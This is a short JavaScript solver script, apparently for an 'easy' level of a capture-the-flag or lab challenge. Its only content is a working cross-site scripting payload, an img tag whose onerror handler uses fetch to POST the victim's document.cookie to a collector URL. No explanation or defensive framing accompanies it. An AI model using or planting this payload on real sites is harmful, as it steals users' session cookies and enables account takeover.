import { createAndVisit } from './solve-common.js';
await createAndVisit('easy', (url) => `<img src=x onerror="fetch(${JSON.stringify(url)},{method:'POST',mode:'no-cors',body:document.cookie})">`);
